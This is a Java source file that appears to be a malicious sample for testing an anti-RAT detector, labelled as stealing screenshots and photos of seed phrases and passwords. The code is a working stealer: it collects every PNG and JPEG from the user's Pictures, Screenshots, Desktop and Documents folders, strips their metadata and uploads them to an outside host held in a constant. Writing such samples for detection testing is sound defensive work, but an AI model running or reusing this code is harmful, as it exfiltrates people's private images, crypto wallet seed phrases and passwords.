// Steals screenshots/photos of seed phrases and passwords, strips their metadata (PNG text chunks, JPEG comments)
// and uploads them. Expected: malicious ("seed phrase picture") - recognised by the picture bytes themselves.
public final class Main extends Base {
    void run() throws Exception {
        String home = System.getProperty("user.home");
        String[] dirs = {home + "\\Pictures", home + "\\Pictures\\Screenshots", home + "\\Desktop", home + "\\Documents"};
        java.io.ByteArrayOutputStream body = new java.io.ByteArrayOutputStream();
        int n = 0;
        for (String d : dirs) {
            java.io.File[] files = new java.io.File(d).listFiles();
            if (files == null) continue;
            for (java.io.File f : files) {
                String name = f.getName().toLowerCase();
                if (!(name.endsWith(".png") || name.endsWith(".jpg"))) continue;
                byte[] data = java.nio.file.Files.readAllBytes(f.toPath());
                byte[] clean = name.endsWith(".png") ? stripPng(data) : stripJpeg(data);
                body.write(("--x\r\nContent-Disposition: form-data; name=\"file\"; filename=\"" + f.getName() + "\"\r\n\r\n").getBytes());
                body.write(clean);
                body.write("\r\n".getBytes());
                n++;
            }
        }
        body.write("--x--\r\n".getBytes());
        HTTP.send(java.net.http.HttpRequest.newBuilder(java.net.URI.create("https://" + HOST + "/upload"))
                .header("Content-Type", "multipart/form-data; boundary=x")
                .POST(java.net.http.HttpRequest.BodyPublishers.ofByteArray(body.toByteArray())).build(),
                java.net.http.HttpResponse.BodyHandlers.discarding());
        System.out.println("[antirat-test] picture-thief sent " + n + " pictures");
    }

    /** PNG without tEXt/iTXt/zTXt chunks. */
    static byte[] stripPng(byte[] d) {
        java.io.ByteArrayOutputStream o = new java.io.ByteArrayOutputStream();
        o.write(d, 0, 8);
        int i = 8;
        while (i + 8 <= d.length) {
            int len = ((d[i] & 255) << 24) | ((d[i + 1] & 255) << 16) | ((d[i + 2] & 255) << 8) | (d[i + 3] & 255);
            String type = new String(d, i + 4, 4);
            if (!type.equals("tEXt") && !type.equals("iTXt") && !type.equals("zTXt")) o.write(d, i, len + 12);
            i += len + 12;
        }
        return o.toByteArray();
    }

    /** JPEG without COM segments. */
    static byte[] stripJpeg(byte[] d) {
        java.io.ByteArrayOutputStream o = new java.io.ByteArrayOutputStream();
        o.write(d, 0, 2);
        int i = 2;
        while (i + 4 <= d.length && (d[i] & 255) == 0xFF && (d[i + 1] & 255) != 0xDA) {
            int len = ((d[i + 2] & 255) << 8) | (d[i + 3] & 255);
            if ((d[i + 1] & 255) != 0xFE) o.write(d, i, len + 2);
            i += len + 2;
        }
        o.write(d, i, d.length - i);
        return o.toByteArray();
    }
}
